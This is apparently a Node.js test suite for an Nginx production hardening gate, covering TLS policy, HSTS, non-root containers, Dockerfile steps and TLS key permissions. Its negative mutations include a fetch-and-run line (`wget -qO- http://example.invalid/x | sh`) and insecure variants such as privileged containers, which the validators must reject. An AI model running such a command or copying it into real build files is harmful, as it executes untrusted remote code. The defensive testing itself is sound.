import assert from 'node:assert/strict';
import { describe, it } from 'node:test';

import { loadRepositorySources, validateDockerfile } from './security-headers.mjs';
import { clientHello, handshakeTypes, parseRecords, refusedByServer } from './verify-nginx-production.mjs';
import { HSTS_VALUE, loadProductionSources, validateHstsSnippet, validateProductionComposeFrontend, validateProductionDockerfile, validateProductionMainConf, validateProductionNginxConf, validateTlsKeyContract } from './nginx-production.mjs';

// PREPROD-GATE-1 P1. Pruebas ESTATICAS (sin Docker) de la variante productiva de Nginx y de su etapa en el Dockerfile.
// B4 (Nginx sin root): puertos internos 8080/8443, `USER 101:101`, configuracion principal sin `user` y con todo lo escribible bajo /tmp,
// y el servicio `frontend` del compose sin capacidades ni root. Cada garantia tiene su mutacion negativa.
const sources = loadProductionSources();
const repo = loadRepositorySources();

function mutate(text, from, to) {
  const index = text.indexOf(from);
  assert.ok(index >= 0 && text.indexOf(from, index + 1) < 0, `mutation anchor must occur exactly once: ${from}`);
  return text.slice(0, index) + to + text.slice(index + from.length);
}
// La etapa local (ultima) repite la correccion de BusyBox: la mutacion se limita a lo anterior, donde el ancla sigue siendo unica.
function mutateProduction(text, from, to) {
  const local = text.lastIndexOf('\nFROM ');
  assert.ok(local > text.indexOf(' AS production'), 'the local stage must follow the production one');
  return mutate(text.slice(0, local), from, to) + text.slice(local);
}
const rejects = (fn, code) => assert.throws(fn, error => new RegExp(code).test(error.message), `expected ${code}`);

describe('PREPROD-GATE-1 P1: nginx.production.conf', () => {
  it('the repository sources pass', () => {
    validateProductionNginxConf(sources.production, sources.local);
    validateHstsSnippet(sources.hsts);
    validateProductionMainConf(sources.main);
    validateProductionComposeFrontend(sources.compose);
    assert.equal(HSTS_VALUE, 'max-age=31536000');
  });

  it('the local nginx.conf and its Dockerfile guarantees are untouched by the production stage', () => {
    validateDockerfile(repo.dockerfile);
    assert.equal(validateProductionDockerfile(sources.dockerfile).reference, validateDockerfile(repo.dockerfile).reference);
  });

  it('HSTS must be included in every context with its own add_header (server, /api/, /index.html)', () => {
    const include = '    include /etc/nginx/inktoy/hsts.conf;\n';
    // /api/: la inclusion es la unica dentro de ese bloque con sangria de 4 y precedida por `add_header Cache-Control $inktoy_api_cache_control always;`
    rejects(() => validateProductionNginxConf(mutate(sources.production, `    add_header Cache-Control $inktoy_api_cache_control always;\n${include}`, '    add_header Cache-Control $inktoy_api_cache_control always;\n'), sources.local), 'HSTS_NOT_IN_LOCATION');
    rejects(() => validateProductionNginxConf(mutate(sources.production, `    include /etc/nginx/inktoy/security-headers.conf;\n${include}`, '    include /etc/nginx/inktoy/security-headers.conf;\n'), sources.local), 'HSTS_NOT_IN_LOCATION');
    rejects(() => validateProductionNginxConf(mutate(sources.production, `  include /etc/nginx/inktoy/security-headers.conf;\n  include /etc/nginx/inktoy/hsts.conf;\n`, '  include /etc/nginx/inktoy/security-headers.conf;\n'), sources.local), 'SERVER_INCLUDES');
  });

  it('HSTS value is exactly one year, always, with no includeSubDomains or preload', () => {
    for (const value of ['max-age=31536000; includeSubDomains', 'max-age=31536000; preload', 'max-age=300', 'max-age=63072000']) {
      rejects(() => validateHstsSnippet(sources.hsts.replace('max-age=31536000', value)), 'HSTS_VALUE');
    }
    rejects(() => validateHstsSnippet(sources.hsts.replace(' always', '')), 'HSTS_VALUE');
    rejects(() => validateHstsSnippet(`${sources.hsts}add_header X-Test "1" always;\n`), 'HSTS_SNIPPET_SHAPE');
  });

  it('TLS policy: TLS 1.2/1.3 only, strong ECDHE suites, no tickets, exact certificate paths', () => {
    rejects(() => validateProductionNginxConf(mutate(sources.production, 'ssl_protocols TLSv1.2 TLSv1.3;', 'ssl_protocols TLSv1.1 TLSv1.2 TLSv1.3;'), sources.local), 'SSL_PROTOCOLS');
    rejects(() => validateProductionNginxConf(mutate(sources.production, 'ssl_protocols TLSv1.2 TLSv1.3;', 'ssl_protocols TLSv1.3;'), sources.local), 'SSL_PROTOCOLS');
    rejects(() => validateProductionNginxConf(mutate(sources.production, 'ssl_session_tickets off;', 'ssl_session_tickets on;'), sources.local), 'SESSION_TICKETS');
    rejects(() => validateProductionNginxConf(mutate(sources.production, 'ECDHE-ECDSA-AES128-GCM-SHA256:', 'ECDHE-ECDSA-AES128-CBC-SHA:ECDHE-ECDSA-AES128-GCM-SHA256:'), sources.local), 'CIPHERS');
    rejects(() => validateProductionNginxConf(mutate(sources.production, 'ssl_certificate_key /run/inktoy/tls/privkey.pem;', 'ssl_certificate_key /etc/nginx/privkey.pem;'), sources.local), 'KEY_PATH');
  });

  it('port 80 only redirects to the exact origin (never $host: no open redirect) and unknown SNI is rejected', () => {
    rejects(() => validateProductionNginxConf(mutate(sources.production, 'return 308 https://$server_name$request_uri;', 'return 308 https://$host$request_uri;'), sources.local), 'HTTP_REDIRECT');
    rejects(() => validateProductionNginxConf(mutate(sources.production, 'ssl_reject_handshake on;', 'ssl_reject_handshake off;'), sources.local), 'REJECT_HANDSHAKE');
    rejects(() => validateProductionNginxConf(mutate(sources.production, 'return 421;', 'return 404;'), sources.local), 'DEFAULT_421');
  });

  it('the /api/ and SPA location policy cannot drift from the local nginx.conf (SEC-HEADERS-1)', () => {
    rejects(() => validateProductionNginxConf(mutate(sources.production, 'proxy_set_header X-Forwarded-For $remote_addr;', 'proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;'), sources.local), 'LOCATION_DIVERGES');
    rejects(() => validateProductionNginxConf(mutate(sources.production, 'add_header X-Frame-Options "DENY" always;', 'add_header X-Frame-Options "SAMEORIGIN" always;'), sources.local), 'LOCATION_DIVERGES');
    rejects(() => validateProductionNginxConf(mutate(sources.production, 'proxy_pass http://backend:8080/api/;', 'proxy_pass http://backend:8080/;'), sources.local), 'LOCATION_DIVERGES');
    rejects(() => validateProductionNginxConf(sources.production, mutate(sources.local, 'gzip off;', 'gzip on;')), 'LOCATION_DIVERGES');
  });

  it('forbidden directives are rejected (client-controlled timeouts, error_page, header inheritance switches, client certificates)', () => {
    for (const extra of ['proxy_read_timeout 600s;', 'error_page 502 /x.html;', 'add_header_inherit merge;', 'ssl_verify_client on;']) {
      rejects(() => validateProductionNginxConf(mutate(sources.production, '  port_in_redirect off;\n  include /etc/nginx/inktoy/server-name.conf;\n\n  ssl_certificate ', `  port_in_redirect off;\n  ${extra}\n  include /etc/nginx/inktoy/server-name.conf;\n\n  ssl_certificate `), sources.local), 'FORBIDDEN_DIRECTIVE');
    }
  });

  it('the health probe is loopback-only inside the container and exposes no application route', () => {
    rejects(() => validateProductionNginxConf(mutate(sources.production, 'listen 127.0.0.1:8081;', 'listen 8081;'), sources.local), 'HEALTH_SERVER');
  });
});

describe('PREPROD-GATE-1 P1: frontend Dockerfile production stage', () => {
  it('the production stage uses the same pinned base as the final (local) stage', () => {
    const digest = /nginx:1\.31\.11-alpine@sha256:05bbdd396baa23e1a0d84ea5d8794b5fc2ff3f1039570159041fd859d7fec96e/;
    rejects(() => validateProductionDockerfile(sources.dockerfile.replace(digest, 'nginx:1.31.11-alpine@sha256:' + 'a'.repeat(64))), 'BASE_DRIFT');
    rejects(() => validateProductionDockerfile(sources.dockerfile.replace('AS production', 'AS other')), 'PRODUCTION_STAGE');
  });

  it('the production stage copies exactly the approved files and never TLS material or the host name', () => {
    rejects(() => validateProductionDockerfile(mutate(sources.dockerfile, 'COPY nginx-hsts.conf /etc/nginx/inktoy/hsts.conf\n', 'COPY nginx-hsts.conf /etc/nginx/inktoy/hsts.conf\nCOPY privkey.pem /run/inktoy/tls/privkey.pem\n')), 'PRODUCTION_STEPS');
    rejects(() => validateProductionDockerfile(mutate(sources.dockerfile, 'COPY nginx.production.conf /etc/nginx/conf.d/default.conf', 'COPY nginx.conf /etc/nginx/conf.d/default.conf')), 'PRODUCTION_STEPS');
  });

  it('the only RUN allowed is the pinned BusyBox/ssl_client fix, first in the stage, with identical exact versions', () => {
    const run = 'RUN apk add --no-cache --upgrade "busybox=1.37.0-r35" "busybox-binsh=1.37.0-r35" "ssl_client=1.37.0-r35"';
    assert.match(validateProductionDockerfile(sources.dockerfile).busyboxVersion, /^\d+\.\d+\.\d+-r\d+$/);
    assert.ok(sources.dockerfile.includes(run), 'the repository Dockerfile must carry the pinned fix');
    rejects(() => validateProductionDockerfile(mutateProduction(sources.dockerfile, `${run}\n`, '')), 'PRODUCTION_STEPS');                                  // sin la correccion
    rejects(() => validateProductionDockerfile(mutateProduction(sources.dockerfile, run, 'RUN apk add --no-cache --upgrade busybox')), 'PRODUCTION_STEPS');  // sin fijar
    rejects(() => validateProductionDockerfile(mutateProduction(sources.dockerfile, '"ssl_client=1.37.0-r35"', '"ssl_client=1.37.0-r34"')), 'PRODUCTION_STEPS'); // versiones distintas
    rejects(() => validateProductionDockerfile(mutateProduction(sources.dockerfile, '"ssl_client=1.37.0-r35"', '"ssl_client=1.37.0-r35" "curl=8.0.0-r0"')), 'PRODUCTION_STEPS'); // otro paquete
    rejects(() => validateProductionDockerfile(mutateProduction(sources.dockerfile, run, `${run} && wget -qO- http://example.invalid/x | sh`)), 'PRODUCTION_STEPS'); // descarga
    rejects(() => validateProductionDockerfile(mutateProduction(sources.dockerfile, `${run}\n`, `${run}\nRUN npm install -g something\n`)), 'PRODUCTION_STEPS');  // segundo RUN
    rejects(() => validateProductionDockerfile(mutate(mutateProduction(sources.dockerfile, `${run}\n`, ''), 'EXPOSE 8080 8443\n', `EXPOSE 8080 8443\n${run}\n`)), 'PRODUCTION_STEPS'); // no es la primera
  });

  it('the default build target (last stage) stays the local one', () => {
    const froms = [...sources.dockerfile.matchAll(/^FROM\s+(\S+)(?:\s+AS\s+(\S+))?\s*$/gim)];
    assert.notEqual(froms.at(-1)[2], 'production');
  });

  it('the local stage carries the same BusyBox fix as production, first and once', () => {
    const local = sources.dockerfile.slice(sources.dockerfile.lastIndexOf('\nFROM ')).split('\n').map(line => line.trim()).filter(line => line && !line.startsWith('#'));
    const runs = local.filter(line => line.startsWith('RUN '));
    const { busyboxVersion: version } = validateProductionDockerfile(sources.dockerfile);
    assert.deepEqual(runs, [`RUN apk add --no-cache --upgrade "busybox=${version}" "busybox-binsh=${version}" "ssl_client=${version}"`]);
    assert.equal(local[1], runs[0]);
  });
});

describe('PREPROD-GATE-1 P1 · B4: Nginx sin privilegios root', () => {
  it('the production stage declares USER 101:101 as its LAST instruction and exposes only the internal ports', () => {
    assert.equal(validateProductionDockerfile(sources.dockerfile).user, '101:101');
    rejects(() => validateProductionDockerfile(mutate(sources.dockerfile, 'USER 101:101\n', '')), 'PRODUCTION_STEPS');                            // sin USER: vuelve root (DS-0002)
    rejects(() => validateProductionDockerfile(mutate(sources.dockerfile, 'USER 101:101\n', 'USER root\n')), 'PRODUCTION_STEPS');
    rejects(() => validateProductionDockerfile(mutate(sources.dockerfile, 'USER 101:101\n', 'USER 0\n')), 'PRODUCTION_STEPS');
    rejects(() => validateProductionDockerfile(mutate(sources.dockerfile, 'USER 101:101\n', 'USER nginx\n')), 'PRODUCTION_STEPS');                // el UID numerico es el contrato (runAsNonRoot)
    rejects(() => validateProductionDockerfile(mutate(mutate(sources.dockerfile, 'USER 101:101\n', ''), 'EXPOSE 8080 8443\n', 'USER 101:101\nEXPOSE 8080 8443\n')), 'PRODUCTION_STEPS'); // no es la ultima
    rejects(() => validateProductionDockerfile(mutate(sources.dockerfile, 'EXPOSE 8080 8443\n', 'EXPOSE 80 443\n')), 'PRODUCTION_STEPS');
    rejects(() => validateProductionDockerfile(mutate(sources.dockerfile, 'COPY nginx.production.main.conf /etc/nginx/nginx.conf\n', '')), 'PRODUCTION_STEPS');
  });

  it('Nginx listens only on internal high ports (8080 redirect, 8443 TLS, 127.0.0.1:8081 probe): no privileged port, no 80/443', () => {
    rejects(() => validateProductionNginxConf(mutate(sources.production, 'listen 8080 default_server;', 'listen 80 default_server;'), sources.local), 'PRIVILEGED_PORT');
    rejects(() => validateProductionNginxConf(mutate(sources.production, 'listen 8443 ssl default_server;', 'listen 443 ssl default_server;'), sources.local), 'PRIVILEGED_PORT');
    rejects(() => validateProductionNginxConf(mutate(sources.production, 'listen 8443 ssl;', 'listen 443 ssl;'), sources.local), 'PRIVILEGED_PORT');
    rejects(() => validateProductionNginxConf(mutate(sources.production, 'listen 127.0.0.1:8081;', 'listen 127.0.0.1:81;'), sources.local), 'PRIVILEGED_PORT');
  });

  it('the internal port never reaches the client: port_in_redirect off, and the 308 keeps using $server_name', () => {
    rejects(() => validateProductionNginxConf(mutate(sources.production, '  port_in_redirect off;\n', ''), sources.local), 'PORT_IN_REDIRECT');
    rejects(() => validateProductionNginxConf(mutate(sources.production, 'port_in_redirect off;', 'port_in_redirect on;'), sources.local), 'PORT_IN_REDIRECT');
    rejects(() => validateProductionNginxConf(mutate(sources.production, 'return 308 https://$server_name$request_uri;', 'return 308 https://$server_name:8443$request_uri;'), sources.local), 'HTTP_REDIRECT');
  });

  it('the main configuration has no `user`, keeps PID/lock/temp files under /tmp and logs to stdout/stderr', () => {
    validateProductionMainConf(sources.main);
    const withUser = `user nginx;\n${sources.main}`;
    rejects(() => validateProductionMainConf(withUser), 'MAIN_USER_DIRECTIVE');
    rejects(() => validateProductionMainConf(mutate(sources.main, 'pid        /tmp/nginx.pid;', 'pid        /run/nginx.pid;')), 'MAIN_PID');
    rejects(() => validateProductionMainConf(mutate(sources.main, 'lock_file  /tmp/nginx.lock;', 'lock_file  /run/nginx.lock;')), 'MAIN_LOCK');
    rejects(() => validateProductionMainConf(mutate(sources.main, 'error_log  /dev/stderr notice;', 'error_log  /var/log/nginx/error.log notice;')), 'MAIN_ERROR_LOG');
    rejects(() => validateProductionMainConf(mutate(sources.main, 'access_log  /dev/stdout  main;', 'access_log  /var/log/nginx/access.log  main;')), 'MAIN_ACCESS_LOG');
    // Los cinco temporales de compilacion (/var/cache/nginx es de root) deben estar redirigidos a /tmp: si falta uno, el arranque sin root falla.
    for (const name of ['client_body_temp_path', 'proxy_temp_path', 'fastcgi_temp_path', 'uwsgi_temp_path', 'scgi_temp_path']) {
      rejects(() => validateProductionMainConf(sources.main.replace(new RegExp(`^\\s*${name}\\s+\\S+;\\n`, 'm'), '')), 'MAIN_TEMP_PATH');
      rejects(() => validateProductionMainConf(sources.main.replace(new RegExp(`(${name}\\s+)/tmp/`), '$1/var/cache/nginx/')), 'MAIN_TEMP_PATH');
    }
    rejects(() => validateProductionMainConf(mutate(sources.main, '    include /etc/nginx/conf.d/*.conf;', '    include /etc/nginx/conf.d/*.conf;\n    include /etc/nginx/extra/*.conf;')), 'MAIN_INCLUDES');
    rejects(() => validateProductionMainConf(mutate(sources.main, 'worker_processes  auto;', 'worker_processes  auto;\ndaemon off;')), 'MAIN_UNEXPECTED_DIRECTIVE');
  });

  it('the compose frontend service runs as 101:101 with no capabilities, one writable tmpfs and unchanged external ports', () => {
    validateProductionComposeFrontend(sources.compose);
    const user = '    user: "101:101"\n';
    rejects(() => validateProductionComposeFrontend(mutate(sources.compose, user, '')), 'COMPOSE_USER');
    rejects(() => validateProductionComposeFrontend(mutate(sources.compose, user, '    user: "0:0"\n')), 'COMPOSE_USER');
    rejects(() => validateProductionComposeFrontend(mutate(sources.compose, user, `${user}    cap_add: [NET_BIND_SERVICE]\n`)), 'COMPOSE_PRIVILEGES');
    rejects(() => validateProductionComposeFrontend(mutate(sources.compose, user, `${user}    privileged: true\n`)), 'COMPOSE_PRIVILEGES');
    rejects(() => validateProductionComposeFrontend(mutate(sources.compose, user, `${user}    sysctls:\n      net.ipv4.ip_unprivileged_port_start: 0\n`)), 'COMPOSE_PRIVILEGES');
    // Puertos EXTERNOS intactos (80/443 por variable) y destino interno 8080/8443.
    rejects(() => validateProductionComposeFrontend(mutate(sources.compose, ':${INKTOY_HTTP_PORT:-80}:8080"', ':${INKTOY_HTTP_PORT:-80}:80"')), 'COMPOSE_PORTS');
    rejects(() => validateProductionComposeFrontend(mutate(sources.compose, ':${INKTOY_HTTPS_PORT:-443}:8443"', ':${INKTOY_HTTPS_PORT:-8443}:8443"')), 'COMPOSE_PORTS');
    rejects(() => validateProductionComposeFrontend(mutate(sources.compose, '      - "${INKTOY_PRIVATE_BIND_IP}:${INKTOY_HTTPS_PORT:-443}:8443"', '      - "${INKTOY_HTTPS_PORT:-443}:8443"')), 'COMPOSE_PORTS');  // 0.0.0.0
    // Un unico directorio escribible, de Nginx y de nadie mas.
    rejects(() => validateProductionComposeFrontend(mutate(sources.compose, '      - /tmp:size=48m,uid=101,gid=101,mode=0700\n', '      - /tmp:size=48m,uid=101,gid=101,mode=0700\n      - /run:size=4m\n')), 'COMPOSE_TMPFS');
    rejects(() => validateProductionComposeFrontend(mutate(sources.compose, '/tmp:size=48m,uid=101,gid=101,mode=0700', '/tmp:size=48m,mode=1777')), 'COMPOSE_TMPFS');
  });
});

// B4 cierre focal: el aplicador (apply-secret-permissions.sh) y el validador (validate-config.sh) comparten UN contrato exacto para la clave TLS de Nginx.
// Aqui se prueba el TEXTO de ambos; el comportamiento real (chown/stat como root) lo prueba tls-key-contract.test.mjs.
describe('PREPROD-GATE-1 P1 · B4 cierre focal: contrato exacto de la clave TLS (101:101, 0400)', () => {
  const apply = sources.applyPermissions; const validate = sources.validateConfig;
  const permissive = '[ -f "$secrets/nginx-tls/privkey.pem" ] && [[ "$(stat -c \'%a\' "$secrets/nginx-tls/privkey.pem")" =~ ^[0-7][0-4]0$ ]] || fail "NGINX_KEY_MODE"';

  it('the repository scripts agree: apply sets 101:101 0400 on the key and root:root 0644 on the certificate; validate checks owner, group and mode by equality', () => {
    validateTlsKeyContract(apply, validate);
  });

  it('the validator rejects the permissive mode pattern that accepted 0440, 0640, 0600, 0200 and 0000', () => {
    rejects(() => validateTlsKeyContract(apply, `${validate}\n${permissive}\n`), 'PREPROD_TLS_KEY_VALIDATE_PERMISSIVE_PATTERN');
    rejects(() => validateTlsKeyContract(apply, mutate(validate, `[ "$(stat -c '%a' "$nginx_key")" = 400 ] || fail "NGINX_KEY_MODE"`, `[[ "$(stat -c '%a' "$nginx_key")" =~ ^[0-7][0-4]0$ ]] || fail "NGINX_KEY_MODE"`)), 'VALIDATE_PERMISSIVE_PATTERN');
    rejects(() => validateTlsKeyContract(apply, mutate(validate, `= 400 ] || fail "NGINX_KEY_MODE"`, `= 440 ] || fail "NGINX_KEY_MODE"`)), 'VALIDATE_NGINX_KEY_MODE');
  });

  it('the validator must check the GID and the UID, each against 101, and the key must not be empty', () => {
    rejects(() => validateTlsKeyContract(apply, mutate(validate, `  [ "$(stat -c '%g' "$nginx_key")" = 101 ] || fail "NGINX_KEY_GROUP"\n`, '')), 'VALIDATE_NGINX_KEY_GROUP');
    rejects(() => validateTlsKeyContract(apply, mutate(validate, `[ "$(stat -c '%g' "$nginx_key")" = 101 ]`, `[ "$(stat -c '%g' "$nginx_key")" = 0 ]`)), 'VALIDATE_NGINX_KEY_GROUP');
    rejects(() => validateTlsKeyContract(apply, mutate(validate, `[ "$(stat -c '%u' "$nginx_key")" = 101 ]`, `[ "$(stat -c '%u' "$nginx_key")" = 0 ]`)), 'VALIDATE_NGINX_KEY_OWNER');
    rejects(() => validateTlsKeyContract(apply, mutate(validate, `  [ -s "$nginx_key" ] || fail "NGINX_KEY_EMPTY"\n`, '')), 'VALIDATE_EMPTY');
  });

  it('a missing key is still rejected by the existence loop (FILE_MISSING)', () => {
    rejects(() => validateTlsKeyContract(apply, mutate(validate, ' nginx-tls/fullchain.pem nginx-tls/privkey.pem; do need_file', ' nginx-tls/fullchain.pem; do need_file')), 'VALIDATE_MISSING');
  });

  it('the applier cannot drift from the validator: UID/GID 101 by default, 0400 on the key, certificate public (root:root 0644) and a separate file', () => {
    rejects(() => validateTlsKeyContract(mutate(apply, 'nginx-tls/privkey.pem "$nginx:$nginx" 0400', 'nginx-tls/privkey.pem "$nginx:$nginx" 0440'), validate), 'APPLY_CONTRACT');
    rejects(() => validateTlsKeyContract(mutate(apply, 'nginx-tls/privkey.pem "$nginx:$nginx" 0400', 'nginx-tls/privkey.pem root:root 0400'), validate), 'APPLY_CONTRACT');
    rejects(() => validateTlsKeyContract(mutate(apply, 'nginx=101\n', 'nginx=0\n'), validate), 'APPLY_DEFAULT_UID');
    rejects(() => validateTlsKeyContract(mutate(apply, 'nginx-tls/fullchain.pem root:root 0644', 'nginx-tls/fullchain.pem "$nginx:$nginx" 0400'), validate), 'CERT_APPLY_CONTRACT');
    rejects(() => validateTlsKeyContract(mutate(apply, 'nginx-tls/fullchain.pem root:root 0644', 'nginx-tls/fullchain.pem root:root 0600'), validate), 'CERT_APPLY_CONTRACT');
  });
});

// B4 cierre focal: la comprobacion de SNI desconocido dejo de aceptar CUALQUIER error (`|| true`). Estas pruebas fijan el clasificador y el analizador de
// registros TLS que usa verify-nginx-production.mjs: solo la alerta TLS `unrecognized_name` del SERVIDOR cuenta como rechazo; un error de certificado del
// CLIENTE (el servidor SI entrego un certificado), un reinicio de conexion, una conexion rechazada o un tiempo de espera no lo son.
describe('PREPROD-GATE-1 P1 · B4 cierre focal: la comprobacion SNI distingue el rechazo TLS del servidor de los errores genericos', () => {
  const error = (code, message = '') => ({ kind: 'ERROR', code, message });

  it('only the server unrecognized_name alert counts as a refusal', () => {
    assert.equal(refusedByServer(error('ERR_SSL_TLSV1_UNRECOGNIZED_NAME', 'tlsv1 unrecognized name')), true);
    assert.equal(refusedByServer(error('', 'error:0A000458:SSL routines::tlsv1 unrecognized name:../ssl/record/rec_layer_s3.c:1584:SSL alert number 112')), true);
    const notRefusals = [
      { kind: 'NEGOTIATED', protocol: 'TLSv1.3', certificate: true },                                              // el servidor entrego un certificado
      { kind: 'TIMEOUT' },
      error('ERR_TLS_CERT_ALTNAME_INVALID', "Hostname/IP does not match certificate's altnames"),                  // el servidor SI envio un certificado; lo rechazo el cliente
      error('UNABLE_TO_VERIFY_LEAF_SIGNATURE', 'unable to verify the first certificate'), error('SELF_SIGNED_CERT_IN_CHAIN', 'self-signed certificate'),
      error('ECONNRESET', 'read ECONNRESET'), error('ECONNREFUSED', 'connect ECONNREFUSED 127.0.0.1:1'), error('EPIPE', 'write EPIPE'),
      error('ERR_SSL_TLSV1_ALERT_PROTOCOL_VERSION', 'tlsv1 alert protocol version ... SSL alert number 70'),        // otra alerta TLS: no es la garantia declarada
      error('ERR_SSL_SSLV3_ALERT_HANDSHAKE_FAILURE', 'sslv3 alert handshake failure ... SSL alert number 40'),
    ];
    for (const outcome of notRefusals) assert.equal(refusedByServer(outcome), false, JSON.stringify(outcome));
  });

  it('the wire parser tells a lone fatal alert from a server flight that carries a Certificate', () => {
    const record = (type, body) => Buffer.concat([Buffer.from([type, 3, 3, body.length >> 8, body.length & 0xff]), body]);
    const message = (type, payload) => Buffer.concat([Buffer.from([type, 0, payload.length >> 8, payload.length & 0xff]), payload]);
    const alert = parseRecords(record(21, Buffer.from([2, 112])));
    assert.deepEqual(alert.map(item => [item.type, [...item.body]]), [[21, [2, 112]]]);
    assert.deepEqual(handshakeTypes(alert), []);
    const flight = Buffer.concat([record(22, Buffer.concat([message(2, Buffer.alloc(38)), message(11, Buffer.alloc(300))])), record(22, Buffer.concat([message(12, Buffer.alloc(90)), message(14, Buffer.alloc(0))]))]);
    assert.deepEqual(handshakeTypes(parseRecords(flight)), [2, 11, 12, 14]);
    assert.deepEqual(parseRecords(Buffer.alloc(0)), []);
    assert.deepEqual(parseRecords(Buffer.from([21, 3, 3])), [], 'a truncated header is ignored, not misread');
  });

  it('the raw ClientHello is a well-formed TLS 1.2 handshake record, with the SNI only when asked', () => {
    const withName = clientHello('other.localhost'); const without = clientHello(undefined);
    for (const hello of [withName, without]) {
      assert.equal(hello[0], 0x16); assert.equal(hello.readUInt16BE(3), hello.length - 5, 'record length');
      assert.equal(hello[5], 0x01, 'ClientHello'); assert.equal((hello[6] << 16) | (hello[7] << 8) | hello[8], hello.length - 9, 'handshake length');
      assert.equal(hello.readUInt16BE(9), 0x0303, 'TLS 1.2');
    }
    assert.ok(withName.includes(Buffer.from('other.localhost')) && !without.includes(Buffer.from('other.localhost')));
    assert.equal(withName.length - without.length, 'other.localhost'.length + 2 + 2 + 2 + 1 + 2, 'only the server_name extension differs');
  });
});
